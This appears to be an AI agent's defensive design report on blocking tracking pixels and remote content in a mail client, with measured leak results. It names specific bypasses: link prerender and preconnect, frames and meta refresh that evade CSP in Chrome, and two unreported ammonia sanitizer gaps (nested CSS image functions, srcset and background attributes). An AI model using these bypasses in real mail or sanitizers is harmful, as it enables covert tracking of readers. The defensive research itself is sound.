# Kin mail privacy layer: remote content and tracker blocking

Scope: requirement R4 ("be sure we block trackign pixes calling out unles they approve"), as an
enforced guarantee. How others do it; the complete catalogue of ways an HTML message can cause a
network request; the layered enforcement design and what each layer actually guarantees, measured in
a real browser; Rust building blocks; tracker lists and their licences; the approval model as JMAP
data; the test plan. Requirements R14 (sealed by default), R16 (offline) and R15, R17 to R21 are
covered where they touch this topic (section 9).

Date: 2026-11-22. `$T` = `/private/tmp/claude-501/-Users-carter--claude-spares-spare-pbbIBp/5a86cad3-677d-434a-9f38-720ddc5b6695/scratchpad/research/scratch-tracking`
(harness, results, downloaded sources). `$R` = the parent `research` directory (sibling reports).

Evidence markers: **[M]** measured by running code (this session or the previous agent's runs, with
the result file named); **[V]** verified by reading the primary source in this session (a saved copy
under `$T/fetch` or a page fetched today); **[R]** recalled or secondary, not verified; **[A]**
assumption or design choice of this report.

---

## 0. Summary

**The guarantee (G0).** Rendering a message, a preview, a notification, a reply quote, a print or an
attachment preview causes no network activity derived from message content (no DNS lookup, no TCP
connection, no HTTP request, to any host, including Kin's own) until the user approves remote content
for that message or its authenticated sender. After approval, the only network activity is Kin's
engine fetching the approved, non-tracker resources through Kin's proxy, once, and the rendering
surface itself still has no network access at all.

**What was measured (section 1).** A 136-vector hostile corpus (one unique hostname and one TCP
canary per vector; HTTP, bare-TCP and, new in this session, DNS-level observation through Chrome
NetLog with real resolution) was run in headless Chrome 158.0.8127.37 under nine rendering
configurations and three ammonia configurations. Headline numbers [M]:

- No protection: 98 of 115 auto-firing vectors reached the network (95 HTTP requests, 2 bare TCP
  connections, 1 DNS-only lookup).
- iframe `sandbox` without `allow-scripts`, no CSP: 94 (sandbox stops only script, event handlers,
  `javascript:` and meta refresh).
- iframe `sandbox` + `Content-Security-Policy: default-src 'none'; img-src data: blob:; ...`: **6
  still leak**, in every CSP delivery variant tried (meta element, response header, header-delivered
  `sandbox` directive, inherited top-level policy):
  `<link rel=prerender>` (full GET with `Sec-Purpose: prefetch`, User-Agent and Accept-Language),
  `<link rel=preconnect>` and `rel="dns-prefetch preconnect"` (TCP connect), `<iframe src>` and
  `<frame src>` (TCP connect, no request), `<link rel=dns-prefetch>` (DNS lookup). CSP Level 3 says
  prefetch and prerender requests fall under `default-src` and resource hints under the union of the
  source lists [V csp3-ed.txt:1712-1715, 3095]; Chrome 158 does not enforce this.
- A script-enabled frame (`sandbox="allow-scripts"`, CSP header with a script hash, content inserted
  with `innerHTML`) leaks the same class **plus `<meta http-equiv=refresh>`** (full GET):
  `allow-scripts` lifts the sandbox flag that blocks automatic refresh, and CSP has no navigation
  control. `$R/client.md` §1.9 measured the same independently with its own harness.
- A correctly configured sanitizer alone (ammonia 4.2.5, remote schemes removed) stopped all 136.
  The same sanitizer configured the way a mail integrator plausibly would (style attributes,
  `srcset`, table `background`) leaked 7, through two ammonia gaps found here: CSS `url()` nested in
  `image-set()`/`cross-fade()` is not scheme-filtered (`style.rs:225-258`), and `srcset` and
  `background` are not treated as URL attributes (`lib.rs:2738-2750`).

**Consequence.** "A sanitizer bug still cannot call out because of sandbox plus CSP" is false in
today's Chrome for one whole class of elements (link hints, frames, meta refresh). The design
therefore does not let the browser parse sender HTML at all: the Rust sanitizer emits a **typed,
URL-free render tree**, and a fixed-table DOM builder inside a script-only opaque-origin frame
creates nodes from it. Link, meta, base, iframe and frame elements and URL-bearing attribute values
are unrepresentable in that tree, so the residual class cannot occur even if the sanitizer misfiles
an element; CSP remains the backstop for the historically common bug class (URLs in attributes and
CSS): all 88 vectors of that class that made requests under the sandbox alone made none under sandbox
plus CSP [M].

### 0.1 Decisions at a glance

| # | Decision | Recommendation | Strongest alternative, and why it loses | Confidence |
|---|---|---|---|---|
| D1 | Guarantee | G0 above, tested in CI on every release as zero canary events per vector, per engine | "Block remote images" (Gmail, Thunderbird, Roundcube wording): only covers what a sanitizer knows about; 2026 alone brought five Roundcube remote-image-blocking bypass CVEs (section 5.2) | high |
| D2 | What the browser receives | A typed render tree from `kin-sanitizer` (Rust, same crate on server and in WASM), never sender HTML. Builder with a fixed element table inside the frame | Sanitized HTML string into a sandboxed `srcdoc` (the RFC 8621 §9.2 model; Close and Open-Xchange per client.md): re-parse in the browser (mXSS family) and the six measured CSP-proof leaks become reachable through any sanitizer element bug | high |
| D3 | Rendering surface | `$R/client.md` §5.3 option A: opaque-origin iframe, `sandbox="allow-scripts"` only, a constant Kin-served document whose policy comes as headers, including the CSP `sandbox allow-scripts` directive so a lost attribute still sandboxes it; `style-src 'none'` with CSSOM-only styling, hash-only `script-src`, `img-src blob: data:`, `no-referrer`; never loosened by approval; images as bytes turned into frame-minted `blob:` URLs. Served from the app origin and precached by the service worker (offline), or from a separate registrable domain in hardened deployments | Same-origin script-less frame built by the parent: works in Chrome [M] but WebKit bug 218086 (open since 2020-10-22) blocks parent event listeners, so link interception fails on Safari [V], and same-origin leaks the app origin as `Referer` [M]. A `srcdoc` skeleton with a meta CSP: measured equal for blocking (C3 = C4) and kept as the fallback, but a lost `sandbox` attribute would leave it same-origin with the shell | medium-high |
| D4 | Sanitizer engine | `kin-sanitizer` (the crate `$R/client.md` names) written on `html5ever` 0.40.1 + `cssparser` 0.38.0 + `url` 2.5.9, emitting the typed tree and the remote-reference table; ammonia 4.2.5 as a differential test oracle and source of tested allowlists | ammonia as the engine (`$R/client.md` §5.2, `$R/ecosystem.md` §4.29): string output (forces a re-parse), DOM output only under `cfg(ammonia_unstable)`, no `<style>` block filtering (panics if combined with style-property filtering), and the two measured remote-content gaps | high |
| D5 | Where it runs | Both: at ingest in RAM before sealing (remote-content report, summary, tracker verdicts, consistent with the E2EE ingest path), and in the client at render time (authoritative for display; required for PGP/S-MIME mail, offline, and re-sanitizing on upgrade) | Server-only: impossible for sender-encrypted mail and offline; client-only: no report for notifications and list views | high |
| D6 | Default | Nothing loads. Approval choices: load once, always for this sender, always for this domain, never. Known trackers stay blocked after approval | Proxy everything on open (Gmail, HEY, Proton web): violates R4 as written, and the fetch at open time still reports the open | high |
| D7 | When approved content is fetched | "Load once": at approval. "Always" senders: at delivery (hosted accounts, server-side) or at background sync (sealed accounts, client-side), never at open | Fetch only at open (`$R/product.md` §Remote content item 6): leaks open time for every approved sender, for no gain; disagreement recorded in section 10 | medium |
| D8 | Proxy | `kin-rcproxy` crate: fetches only URLs that carry an ingest-minted ticket (`$R/e2ee.md` D23) or that the server itself recorded; one fetch per (message, resource), bytes stored with the message (sealed in sealed accounts), never re-fetched on reopen; strips everything identifying; SSRF guard resolves once and pins; raster only, transcoded; SVG refused; published User-Agent | Camo-style stateless signed-URL proxy fetching on every view: each view is a new upstream request, so reopen counts and timing leak, and caching becomes a cross-user problem | high |
| D9 | Tracker intelligence | Own Apache-2.0 list (vendor host/path shapes) seeded from BSD-3 (MailTrackerBlocker, Simplify) and Apache-2.0 (Trocker, DuckDuckGo tracking parameters) sources with attribution, plus structural heuristics; EasyPrivacy as an optional operator download | Bundle Disconnect or DuckDuckGo Tracker Radar: CC BY-NC-SA 4.0, incompatible with an Apache-2.0 product others may run commercially [V] | high |
| D10 | Trust decisions | `SenderRule` objects (vendor capability, as proposed in `$R/jmap.md` §9.2, refined in section 7); "always" offered and applied only when the message has `dmarc=pass` (RFC 9989) for the From domain, or aligned DKIM where no DMARC policy exists | Thunderbird/Tuta-style trust keyed on the From address alone: spoofable, so a forged message inherits trust [V Thunderbird source] | high |
| D11 | Links | Anchors in the frame carry only an index; clicks go to the parent, which shows the true destination, unwraps known redirectors locally (Amazon SES, Google, Safe Links, ...), strips tracking parameters, then opens with `noopener,noreferrer` | Keep real `href`s with `rel=noreferrer`: hostnames in the DOM, browser prefetch heuristics, `ping`, and no place to show the destination | high |
| D12 | Replies, forwards, print, previews | All derived from the render tree; approved images inlined as `cid:` parts in outgoing mail; unapproved references dropped; notifications text-only | Quote the original HTML: Thunderbird CVE-2022-3033 and CVE-2022-45414 show the composer calling out on quoted content [V] | high |
| D13 | Attachments, calendar, contacts | Never dereference URIs from iCalendar, vCard, `message/external-body`, `X-Mozilla-External-Attachment-URL`; HTML attachments go through the same pipeline; SVG shown only as an image; PDFs in PDF.js inside a no-network frame | Hand attachments to the browser: built-in viewers are outside Kin's CSP; Thunderbird CVE-2025-3932 and CVE-2026-118174 are this mistake [V] | high |
| D14 | Proof | The corpus harness of section 1 extended into CI (Chromium, Firefox, WebKit), plus a browser-as-oracle completeness test on a real marketing corpus | Unit tests of the sanitizer only: cannot see browser behaviour such as the six CSP-proof leaks | high |

---

## 1. What was measured

### 1.1 Harness

| Item | Value | Source |
|---|---|---|
| Browser | Google Chrome 158.0.8127.37, `--headless=new`, fresh profile per mode, `--disable-background-networking --disable-component-update --disable-sync --disable-extensions`, `HttpsUpgrades` off | `$T/scripts/canary.py:185-191` [M] |
| Corpus | 136 vectors: 66 HTML, 9 URL-obfuscation, 41 CSS, 17 SVG, 3 MathML. Trigger classes: 114 auto, 1 timer (2 s animation), 10 inert in modern engines (kept because a sanitizer must still strip them), 8 click, 1 hover, 1 print, 1 scroll | `$T/scripts/corpus.py` [M] |
| Attribution | Every vector gets its own hostname `v<id>.canary.test` and its own TCP listener, so a bare TCP connect (no HTTP bytes) is attributable; `--host-resolver-rules=MAP *.canary.test 127.0.0.1` | `canary.py:44-64, 164-169` [M] |
| Page | One iframe per vector; `<img src=/slow>` holds the load event 5 s so timers can fire; "tiny" mode packs all 136 frames into the 1200x900 viewport | `canary.py:95-120` [M] |
| DNS observation (new) | Chrome NetLog (`--log-net-log --net-log-capture-mode=Everything`) with the resolver rule narrowed so vector hostnames go to the real resolver (`.test` names, RFC 6761; the local resolver answers NXDOMAIN, verified with `dig`), then every `HOST_RESOLVER_*` event naming a vector host is counted | `$T/scripts/netlog_dns_run.py`, `netlog_parse.py` [M] |
| Scripted frame (new) | Opaque-origin frame with `allow-scripts`, document served with a CSP header whose `script-src` is the hash of a one-line bootstrap; the parent posts the vector HTML; bootstrap A assigns `innerHTML`, bootstrap B uses `DOMParser` + `importNode` | `$T/scripts/scripted_frame.py` [M] |
| ammonia probes | The rendered corpus piped through ammonia 4.2.5 (`=4.2.5`, html5ever 0.40.1 in `Cargo.lock`) under three configurations, then rendered without CSP | `$T/ammonia_probe/src/main.rs`, `canary.py:86-92` [M] |

Configurations (exact strings; `CSP` = `default-src 'none'; img-src data: blob:; style-src 'unsafe-inline'; font-src 'none'; form-action 'none'; base-uri 'none'`, `canary.py:27-28`):

| Id | Rendering configuration |
|---|---|
| C0 | `<iframe srcdoc>`, no sandbox, no CSP (same origin as the page) |
| C1 | `sandbox="allow-popups allow-popups-to-escape-sandbox"` + `srcdoc`, no CSP |
| C2 | `srcdoc` whose first element is `<meta http-equiv="Content-Security-Policy" content="CSP">`, no sandbox |
| C3 | C1 + the meta CSP (C3s: the same plus `allow-same-origin`) |
| C4 | sandboxed iframe `src` on a second host; response headers `Content-Security-Policy: sandbox allow-popups allow-popups-to-escape-sandbox; CSP` and `X-DNS-Prefetch-Control: off` |
| C5 | C3 inside a top-level page that itself sends `Content-Security-Policy: default-src 'none'; img-src 'self' data: blob:; style-src 'unsafe-inline'; form-action 'none'; base-uri 'none'` |
| C6 | `sandbox="allow-scripts allow-popups allow-popups-to-escape-sandbox"`, second host, header `default-src 'none'; script-src 'sha256-…'; img-src data: blob:; style-src 'unsafe-inline'; font-src 'none'; form-action 'none'; base-uri 'none'`, `Referrer-Policy: no-referrer`, `X-DNS-Prefetch-Control: off`; content set with `document.body.innerHTML` |
| C7 | C6 with `DOMParser().parseFromString()` and `importNode()` of the parsed body's children |
| A-def / A-nor / A-mail | ammonia output rendered in C0 and C1. A-def: `Builder::default()`. A-nor: `url_schemes({cid, mailto})`, `UrlRelative::Deny`. A-mail: A-nor + `style` attribute with `filter_style_properties` (24 properties incl. `background-image`, `border-image`, `list-style-image`, `cursor`, `content`, `mask-image`, `filter`, `clip-path`, `shape-outside`) + `table/td background` + `img srcset, lowsrc` |

### 1.2 Which vectors leaked, per configuration [M]

R = HTTP request reached the canary; C = TCP connection only (no request bytes); D = DNS lookup only.
Counts are over the 115 auto and timer vectors.

| Config | R | C | D | Reached | Files |
|---|---|---|---|---|---|
| C0 | 95 vectors | h27 h64 | h26 | 98 | `results/canary-run3-tiny.json`, `netlog-dns-control-summary.json` |
| C1 | 91 vectors (C0 minus h32 h37 h38 h39 h40, plus h48) | h27 h64 | h26 | 94 | `canary-run3-tiny.json`, `netlog-dns-summary.json` |
| C2 | h28 h32 | h16 h18 h27 h64 | h26 | 7 | `canary-run2.json`, `netlog-dns-summary.json` |
| C3 | h28 | h16 h18 h27 h64 | h26 | 6 | `canary-run2.json`, `canary-run3-tiny.json`, `netlog-dns-summary.json` |
| C3s | h28 (with `Referer: http://app.canary.test:<port>/`) | h16 h18 h27 h64 | not run | 5+ | `canary-run3-tiny.json` |
| C4 | h28 | h16 h18 h27 h64 | h26 | 6 | `canary-run2.json`, `netlog-dns-summary.json` |
| C5 | h28 | h16 h18 h27 h64 | not run | 5+ | `canary-run2.json` |
| C6 | h28 h32 | h16 h27 h64 | h26 | 6 | `canary-run6-scripted.json`, `netlog-scripted-dns-summary.json` |
| C7 | h63 | h16 h18 | none | 3 | same |
| A-def | h01 h10 h47 h50 h51 h52 h53 h55 h67 u01 u02 u03 u04 u06 u07 u09 | none | n/a | 16 | `ammonia-default.json` |
| A-nor | none | none | n/a | 0 | `ammonia-noremote.json` |
| A-mail | c16 c17 c18 h02 h07 h08 h66 | none | n/a | 7 | `ammonia-mailstyle.json` |

The vectors named above: h16 `<iframe src>`, h18 `<frameset><frame src>`, h26 `<link rel=dns-prefetch>`,
h27 `<link rel=preconnect>`, h28 `<link rel=prerender>` (in head), h32 `<meta http-equiv=refresh>`,
h37 inline `<script>`, h38 `onerror` handler, h39 `<svg onload>`, h40 `javascript:` iframe, h48
`<noscript><img>`, h63 `<link rel=prerender>` after body content, h64 `rel="dns-prefetch preconnect"`.
The per-vector table with all columns is in section 3.

Reading the table:

1. **The sandbox (C0 to C1) removes only script-driven vectors and meta refresh.** h32 stops because
   the sandboxed-automatic-features flag blocks declarative refresh [V html-semantics.txt:1213-1218];
   that flag is lifted by `allow-scripts` [V html-browsers.txt:1008-1012], which is why h32 returns
   in C6. h48 *appears* under the sandbox: without scripting, `<noscript>` content is parsed as
   markup. A sanitizer that parses with scripting on and a renderer with scripting off disagree
   about the same bytes; this is the parser-differential class in miniature.
2. **CSP removes every fetch-directive request** (images, CSS, fonts, media, objects, SVG/MathML
   resources): 88 vectors that made requests under C1 made none under C3. What survives is the set
   of things Chrome does not route through the fetch-directive check: the `prerender` link (it
   arrives as a NoState-prefetch style GET with `Sec-Purpose: prefetch`), preconnect, dns-prefetch,
   and the speculative connection Chrome opens for a frame navigation before the `frame-src` check
   refuses it. Delivery by header (C4), by meta (C3), by the header `sandbox` directive (C4) and by
   inheritance from the embedder (C5) made no difference.
3. **`X-DNS-Prefetch-Control: off` did not stop `<link rel=dns-prefetch>`** in C4 and C6. It is a
   non-standard header aimed at implicit prefetching of anchor hostnames [V mdn/xdns.md]; anchor-
   hostname prefetching (h33, `<meta http-equiv=x-dns-prefetch-control content=on>` plus `<a href>`)
   produced no DNS lookup in any configuration of Chrome 158.
4. **Script-enabled frames add meta refresh (C6) and change which elements survive (C7).**
   `innerHTML` drops `frameset` in body context (no h18) but creates head-only elements in the body
   (h28, h32, h27, h64). `DOMParser` puts links and meta in the inert document's head, so adopting
   only body children dropped them, but a prerender link placed after body content (h63) was adopted
   and fired, and `document.body` of a frameset document is the frameset, so h18 came back.
   Neither bootstrap is a security boundary; both are "what the browser does with leaked markup".
5. **ammonia's defaults are an XSS policy, not a remote-content policy** (A-def keeps any `http(s)`
   `img src`); with remote schemes removed (A-nor) it stopped everything; the plausible mail
   configuration (A-mail) leaked through two gaps described in 1.4.
6. **Timers and lazy loading are not blocked by anything except removing them.** c25 (an animation
   that switches `background-image` after 2 s) fired under C1 only when frames were on screen (run 3);
   in run 2 the frames were stacked below the viewport and Chrome throttles rendering in off-screen
   cross-origin frames, which hid the beacon. h47 (`loading=lazy` 5000 px below the fold) fired in
   C0 and C1 regardless. Both are reading-behaviour beacons once images are allowed.
7. **Seventeen auto vectors never fired at HTTP level in C0 or C1** (h15 track, h22 object
   codebase, h30 icon, h31 manifest, h33, h57 `rel=next`, h60/h61 speculation rules, h62
   `attributionsrc`, h63 prerender after body content, u05 `http:/host` against an `http:` base, c14
   and s10 external SVG filters, s03 external `<use>`, s12 and s16 SMIL on fill/style, and h26, which
   is DNS-only). Several are live elsewhere: h63 fired in C7, speculation rules and icons act in
   top-level documents, and `http:/host` is absolute against an `https:` base, i.e. in production.
   The sanitizer strips all of them anyway.

### 1.3 What a leaked request carries [M]

From the captured request heads (`request_heads` in the run files):

| Header | Opaque sandbox (C1, C3, C4, C6) | Same origin (C2, C3s; C0 heads were not recorded) |
|---|---|---|
| `User-Agent` | `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/158.0.0.0 Safari/537.36` | same |
| `Accept-Language` | `en-US,en;q=0.9` | same |
| `Referer` | absent on all 91 C1 requests | `http://app.canary.test:<port>/`: the webmail's origin, i.e. which provider or self-hosted domain the recipient uses |
| `Origin` | `null` on the 12 CORS-mode loads (fonts c06 c39 c40; `mask-image` c13; `shape-outside` c15; `clip-path` c19; SVG paint and mask references s09 s11 s14; `modulepreload` h29; `compression-dictionary` h58; `preload as=fetch` h59) | the app origin |
| `Sec-Purpose` | `prefetch` on h28 (prerender) and h25 | same |
| `Range` | on 3 media vectors | same |
| Source IP, time | the reader's address and the open time | same |

Plus, for every request, the per-recipient token the sender put in the URL. A proxy removes the IP,
User-Agent and Accept-Language; only fetching at a time unrelated to opening removes the time.

### 1.4 The two ammonia gaps [V source, M effect]

1. **Nested CSS functions skip URL filtering.** `ammonia-4.2.5/src/style.rs:150-223` filters
   top-level `url(` tokens against `url_schemes`, but any other function (`image-set`,
   `-webkit-image-set`, `cross-fade`, `-webkit-cross-fade`) is copied token by token without
   inspection (`style.rs:225-258`), and the string form `image-set("https://...")` contains no
   `url` token at all. A-mail emitted `background-image:image-set(url(http://...) 1x)` and
   `-webkit-cross-fade(url(...), url(...), 50%)` unchanged, and Chrome fetched them (c16, c17,
   c18). This is the same class as RUSTSEC-2026-0373 (`URL("")` not matched case-insensitively,
   fixed in 4.2.4): "URL filtering ... is not always applied when CSS sanitization is used". Not
   known to be reported; the owner may want to report it upstream (no report was sent from here).
2. **Only some attributes are URL attributes.** `is_url_attr` (`lib.rs:2738-2750`) covers `href`,
   `xlink:href`, `src`, `form action`, `object data`, `formaction`, `a ping`, `video poster`.
   `srcset`, `background`, `lowsrc`, `dynsrc`, `codebase`, `cite`, `longdesc`, `usemap` are not, so
   allowing them bypasses `url_schemes` (h02, h66 `srcset`; h07, h08 `background`). An integrator
   adding legacy table backgrounds, which real mail uses, reopens the leak.

Also confirmed in the source: the DOM output (`Document::to_dom_node`) and `rcdom` are only public
under `cfg(ammonia_unstable)` (`lib.rs:30-34, 3432-3433`); enabling the `style` tag while filtering
style properties panics by design (`lib.rs:1931-1934`, CHANGELOG 4.2.1); parsing uses
`html::ParseOpts::default()`, i.e. scripting on (`lib.rs:2727-2729`), so `<noscript><img>` becomes
visible escaped text (`&lt;img src=...&gt;`, measured).

### 1.5 The parent-built frame (`builder_test.py`, rerun this session) [M]

Parent creates `<iframe sandbox="allow-same-origin allow-popups allow-popups-to-escape-sandbox">`
with a `srcdoc` skeleton holding only the meta CSP, waits for `about:srcdoc`, then builds nodes with
`createElement`:

| Check | Result |
|---|---|
| `blob:` image minted by the parent, inside the same-origin frame | loads (`naturalWidth` 1) |
| remote `<img>` and remote CSS background created by the parent | blocked by the frame's meta CSP; canary received nothing |
| inline `onerror` attribute set by the parent | did not run (scripting disabled in the frame) |
| parent `click` listener on an element in the frame | fired (Chrome) |
| `blob:` URL minted by the parent, used inside an opaque-origin (`allow-scripts` only) frame | **fails** (`error`), so in an opaque frame `blob:` URLs must be minted inside the frame |
| parent access to a frame without `allow-same-origin` | none (`contentDocument` null) |

WebKit bug 218086 "Same domain sandboxed iframe events blocked from parent listener without
allow-scripts" (reported 2020-10-22, status NEW, reproduced on Safari 12.1 to iOS of February 2025)
means the click-interception row fails on Safari [V https://bugs.webkit.org/show_bug.cgi?id=218086].
This is why D3 moves the builder into a script-enabled opaque-origin frame rather than using the
same-origin script-less variant; Safari itself could not be automated here without changing a system
setting, so the Safari behaviour is [V bug report] not [M].

**Styling without `'unsafe-inline'`** (`$T/scripts/cssom_test.py`, this session) [M]: in a
`sandbox="allow-scripts"` `srcdoc` frame whose meta CSP has `style-src 'none'` and a hash-only
`script-src`, the bootstrap's `element.style.setProperty()` applied (`rgb(255, 0, 0)`), a
constructable stylesheet in `document.adoptedStyleSheets` applied (`rgb(1, 2, 3)`), while
`setAttribute('style', …)` and a `<style>` element were both blocked; a frame-minted `blob:` image
and a CSSOM `background-image: url("blob:…")` loaded, and a CSSOM `background-image` pointing at a
remote canary was blocked (no hit). So the builder can style a message entirely through CSSOM, and
any style attribute or style element that somehow appeared in the frame would be inert.

### 1.6 wasm32 build check [M]

`cargo build --release --target wasm32-unknown-unknown`, rustc 1.96.0 (2026-05-25), `opt-level="s"`,
LTO, `panic=abort`, stripped, no `wasm-opt`; one cdylib per crate calling one entry point
(`$T/wasmcheck/src/lib.rs`, `results.txt`, `results2.txt`):

| Crate (version) | Builds | `.wasm` bytes | gzip -9 |
|---|---|---|---|
| ammonia 4.2.5 (with html5ever, cssparser, url) | yes | 888,591 | 296,865 |
| html5ever 0.40.1 + markup5ever_rcdom 0.40.1+unofficial | yes | 551,384 | 183,592 |
| scraper 0.29.0 (no default features) | yes | 549,383 | 183,173 |
| lol_html 3.0.3 | yes | 478,635 | 233,846 |
| svg-hush 0.9.7 | yes | 399,888 | 143,532 |
| cssparser 0.38.0 | yes | 49,746 | 20,159 |
| lightningcss 1.0.0-alpha.72 (no default features) | yes, only with `--cfg getrandom_backend="wasm_js"` (getrandom 0.3 via ahash) | 2,585,364 | 458,109 |

The first build round failed for four crates with empty logs and succeeded on the rerun; treat the
rerun as authoritative. `$R/client.md` §1.5 measured ammonia + html5ever at 731,366 bytes raw and
214,416 compressed with its own pipeline, the same order of magnitude.

### 1.7 Limits of these measurements

- One engine. Only Chrome and Safari are installed; Safari automation requires enabling remote
  automation, a system setting this session must not change. Firefox and WebKit belong in CI (8.4).
- Interaction triggers (hover, click, focus, print, scroll) were not driven. No conclusion depends on
  them: every such vector fetches through `url()` or navigation, which the measured configurations
  already decide.
- DNS observation is from Chrome's own NetLog, not from a resolver; a lookup Chrome satisfies from
  its cache would not appear. Each vector used a fresh hostname, so there was no cache.
- The canary is HTTP on `localhost`-mapped names; behaviour that differs on HTTPS pages (Chrome's
  anchor DNS prefetching is off on HTTPS by default [V mdn/xdns.md, Firefox wording]) can only be
  more restrictive in production.

---

## 2. How others do it

| Product | Default | Mechanism | What still leaks | Approval UX | Evidence |
|---|---|---|---|---|---|
| **Gmail** | Images shown | All images through Google's proxy (`*.googleusercontent.com/proxy/…`); "This protects your users and domain against image-based security vulnerabilities"; admins can list URL patterns that "bypass image proxy protection" (internal images) | Open time and per-recipient URL token: in 2013 the proxy fetched when the message was opened, did no server-side caching (every load a new upstream request), sent a generic User-Agent `… (via ggpht.com)`, no cookies, and transcoded the image. No tracker stripping, no link cleaning | Setting "Ask before displaying external images" | [V knowledge.workspace.google.com image URL proxy allowlist; V words.filippo.io 2013-12-12, flagged by its author as possibly out of date; R gmail.googleblog.com 2013-12] |
| **Apple Mail, Mail Privacy Protection** | Offered at setup | "routes all remote content downloaded by Mail through two separate relays operated by different entities"; "The first knows your IP address, but not any third-party Mail content … The second knows the remote Mail content … but not your IP address"; downloads "in the background by default", "regardless of whether you engage with the email" | That the message reached an Apple device (Litmus: 55 to 60% of all opens are now MPP prefetches, per `$R/product.md`); no tracker removal, so the pixel still fires, just at delivery | One toggle; when private loading fails (VPN) Mail asks before loading directly | [V apple.com/legal/privacy/data/en/mail-privacy-protection; R support.apple.com HT212797 via search] |
| **Fastmail** | Ask (setting: always show, always ask, or ask only for senders outside the address book) | Proxy since 2014: request "comes from the server's address", "a generic browser type and version", "no information at all that identifies the original email or the user" | The post itself concedes the image URL can still carry tracking data; fetch at open; third-party clients are not protected | Banner per message | [V fastmail.com/blog/better-security-and-privacy-through-image-proxying, 2014-09-16; R fastmail.help settings via search] |
| **Proton Mail** | "Block email tracking" on | "We remove known email trackers whenever you receive an email that isn't end-to-end encrypted. We also pre-load other remote images on your behalf using a proxy with a generic IP address and geolocation"; on mobile "as we receive them rather than when you open them"; on the web app "We remove any known Urchin Tracking Module (UTM) or other tracking parameters" from links | Delivery (prefetch confirms arrival); trackers Proton does not know; sender-encrypted (PGP) mail is not scanned; link cleaning is web-only and only for parameters Proton knows | "tracker protection badge at the top of the message" with the number of trackers blocked and links cleaned; "Auto show remote images" can be switched off | [V proton.me/support/email-tracker-protection] |
| **HEY** | Blocking on | Strips known spy pixels "from every email before they land in your inbox" and names them: "we'll tell you exactly who put it in there, and from what email application it came" (49 services listed); bulk-strips "1x1 images, trackers hidden in code"; "routes all images through our own servers first"; proxy identifies itself as `hey.com/imageproxy …`, blocks SVG, caps at 128 MB, is a fork of willnorris/imageproxy | Fetch at open, so unknown trackers learn the open time; link redirectors are not rewritten ("as long as you don't click any links") | Automatic; the named tracker is shown on the message | [V hey.com/spy-trackers; V signalvnoise.com 2020-07-17 (DHH comment "We proxy all images"); proxy details V via `$R/inspiration.md` §2.4.6] |
| **Tuta** | External content blocked | HTML sanitizer plus a strict CSP in the web client (directives not published) | On approval the browser loads directly (no proxy is described): IP, User-Agent, open time | Load per message; trust per sender "stored in the browser cache", so it does not follow the user to other devices | [V tuta.com/blog/content-security-policy, 2024-06-11] |
| **mailbox.org** (OX App Suite) | External images not loaded | Settings → Security: allow per trusted sender or domain, or "Allow pre-loading of externally linked images" for everyone | On approval, direct load; no proxy mentioned | Per sender/domain list | [V mailbox.org/en/news/new-setting-downloading-externally-hosted-images-emails, 2020-07-24] |
| **Thunderbird** | Remote content blocked (`mailnews.message_display.disable_remote_image`, constructor default `true`) | Not a sanitizer: a content-policy hook on every load (`nsMsgContentPolicy::ShouldLoad`). Order: encrypted-without-integrity messages always rejected; per-URL-origin allow/deny exceptions; compose windows handled separately (quoted remote content loads only if the original message was allowed, pasted content only when the composer's `allowRemoteContent` is set); per-message flag `remoteContentPolicy` (0 none, 1 block, 2 allow); RSS exempt; `mail.trusteddomains`; per-sender permission on the principal `chrome://messenger/content/email=<address>` | Bypasses fixed over the years: iframe `srcdoc` objects (CVE-2022-3032), meta refresh on reply (CVE-2022-3033), `video poster` and `object data` when quoting (CVE-2022-45414), `X-Mozilla-External-Attachment-URL` (CVE-2025-3932), external OpenPGP key attachment with NTLM leak on Windows (CVE-2026-118174), decrypted inline PGP rendered under the outer message's CSS (CVE-2026-0818). Sender trust is taken from the From header with no authentication check | Bar: allow for this message, this sender, or a listed origin | [V comm-central `nsMsgContentPolicy.cpp` copy `$T/fetch/tb/nsMsgContentPolicy.cpp:33-43, 48, 86-91, 124-440, 350-361, 589-623, 652-689`; V NVD JSON `$T/fetch/nvd/`] |
| **DuckDuckGo Email Protection** | On, for mail sent to `@duck.com` | Forwarding service that "removes multiple types of hidden email trackers"; "will never save your emails … We don't even save the headers" | Its help pages do not say which tracker types or whether link tracking is handled; only mail to Duck addresses is covered | None (automatic) | [V duckduckgo.com/duckduckgo-help-pages/email-protection/what-is-duckduckgo-email-protection; V spreadprivacy.com 2021-07-20; R press for the per-message list of removed trackers] |
| **Outlook** | Classic desktop: blocks automatic picture download; Outlook.com: loads through a proxy | Outlook.com "helps protect your data by loading external images using an image proxy", setting "Always use the Outlook service to load images" / "Don't use …"; classic: unblock per message, or per sender/domain via Safe Senders; mobile: "Block External Images" | Proxy at open: open time and URL token. Historic NTLM-hash leak without interaction via a UNC path in a reminder property (CVE-2023-23397) | Info bar; Safe Senders list | [V support.microsoft.com external-image-protection-in-outlook-com; R classic and mobile pages via search; R CVE-2023-23397] |
| **MailTrackerBlocker** (Apple Mail plug-in, then App Store app) | n/a | 321 named trackers, 424 patterns, BSD-3-Clause; a generic regex `<img[^>]+(width\s*=["'\s]*[01]p?x?["'\s]\|[^-]width:\s*[01]px)+[^>]*>` and a CSS regex for `background-image`/`content` `url()` | Regex rewriting of HTML: anything the regexes do not anticipate (exactly what the design rules in section 5.3 forbid). Plug-ins stopped working in macOS 14 | ⓧ button lists what was blocked | [V `$T/fetch/lists/mtb.m`, README, LICENSE; commit feed newest 2026-09-12] |
| **Ugly Email** (Gmail extension) | n/a | 58 `NAME@@=REGEX` patterns; extension MIT | List unmaintained since 2022-05-24 and has **no licence file**; extension 4.1.2 (March 2024) | Eyeball icon on tracked mail | [V `$T/fetch/lists/ugly-list.txt`, `lic/` 404s, atom feeds; R AMO listing] |
| **PixelBlock** (Chrome, Gmail) | n/a | Blocks pixels in Gmail's DOM | Store listing last updated 2025-12-01; reviewers report it blocks all images without per-sender control | "Red eye" on tracked mail | [R chromewebstore listing via search] |
| **Trocker** (Chrome, Firefox) | n/a | Apache-2.0; 35 open-tracker vendors (about 138 host patterns) plus a click-tracker list; heuristic detection in Gmail, Yahoo and Outlook.com; a "tracked link bypasser" that redirects to the original target, else warns; v3.4.1 adds `outlook.cloud.microsoft` | Works only inside webmail DOMs it knows | Marks tracked mail and links | [V `$T/fetch/lists/trocker-desc.md`, `trocker-lists.js`, LICENSE; commit feed newest 2026-07-10] |
